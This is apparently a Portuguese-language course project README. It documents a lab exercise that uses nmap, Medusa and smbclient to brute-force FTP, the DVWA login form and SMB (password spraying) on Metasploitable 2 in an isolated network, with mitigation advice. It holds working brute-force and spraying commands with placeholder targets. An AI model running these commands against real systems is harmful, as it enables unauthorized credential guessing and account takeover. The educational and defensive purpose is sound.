# Simulação de Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO com foco em auditoria ofensiva controlada (FTP, Web/DVWA e SMB), documentação técnica, automação e medidas de mitigação.

> **Aviso Legal:** Todo o conteúdo foi elaborado exclusivamente para fins educacionais e execução em ambiente virtualizado e isolado (rede *Host-Only* no VirtualBox), sem qualquer interação com sistemas externos ou não autorizados.

## Status de Execução do Laboratório

Este repositório apresenta a **arquitetura, wordlists, comandos, script de automação e plano de mitigação** para o desafio prático da DIO.

Por restrições de ambiente no momento da entrega, **as VMs (Kali Linux e Metasploitable 2) não foram executadas localmente**, e nenhuma saída de console ou captura de tela foi simulada/forjada. O projeto está estruturado para execução imediata em rede isolada (*Host-Only* no VirtualBox).

## Arquitetura do Laboratório

- **Atacante:** Kali Linux (VM)
- **Alvo:** Metasploitable 2 / DVWA (VM)
- **Rede:** Rede interna / *Host-Only* (sem exposição à Internet)
- **Ferramentas:** `nmap`, `medusa`, `smbclient`

## Resumo dos Cenários e Mitigações

| Serviço | Porta | Técnica | Ferramenta / Módulo | Risco Principal | Mitigação Recomendada |
|---|---|---|---|---|---|
| **FTP** | `21/TCP` | Força bruta (usuário × senha) | `medusa -M ftp` | Credenciais em texto claro e senhas fracas | Desativar FTP, migrar para SFTP/FTPS, usar chaves SSH |
| **HTTP (DVWA)** | `80/TCP` | Automação em formulário web | `medusa -M http` | Ausência de *rate limit* e credenciais padrão | Rate limiting, CAPTCHA, bloqueio temporário, MFA |
| **SMB** | `139, 445/TCP` | Enumeração + *Password Spraying* | `smbclient` + `medusa -M smbnt` | Reuso de senha e exposição lateral na rede | Segmentação/VLAN, bloqueio de 445 na borda, senhas únicas, SMB Signing |

## Execução dos Cenários

### 1. Descoberta de Serviços
```bash
nmap -sV -p 21,80,139,445 <IP_ALVO>
```

### 2. Força Bruta em FTP
```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

### 3. Automação em Formulário Web (DVWA - Brute Force)
Ajuste o cookie de sessão (`PHPSESSID` e `security=low`) conforme sua instância do DVWA:
```bash
medusa -h <IP_ALVO> -u admin -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY:"Username and/or password incorrect." \
  -c "PHPSESSID=<COOKIE>; security=low" -t 2
```

### 4. Password Spraying e Enumeração em SMB
```bash
# Enumeração básica de shares (opcional)
smbclient -L //<IP_ALVO> -N

# Password spraying (1 senha por vez para reduzir bloqueios/ruído)
medusa -h <IP_ALVO> -U wordlists/users.txt -p msfadmin -M smbnt -t 2
```

## Recomendações Gerais de Mitigação

- **Autenticação e Senhas:** Exigir complexidade, MFA/2FA e eliminar credenciais padrão (`msfadmin`, `admin/admin`).
- **Controle de Tentativas:** Implementar *rate limiting*, CAPTCHA após falhas consecutivas e bloqueio temporário de conta.
- **Rede e Superfície de Ataque:** Desabilitar FTP puro (migrar para SFTP), restringir SMB (`TCP 445`) via firewall/segmentação e aplicar *hardening* de serviços.
- **Monitoramento e Resposta:** Centralizar logs de autenticação (SIEM), alertar para picos de falhas e utilizar Fail2Ban / IDS/IPS.
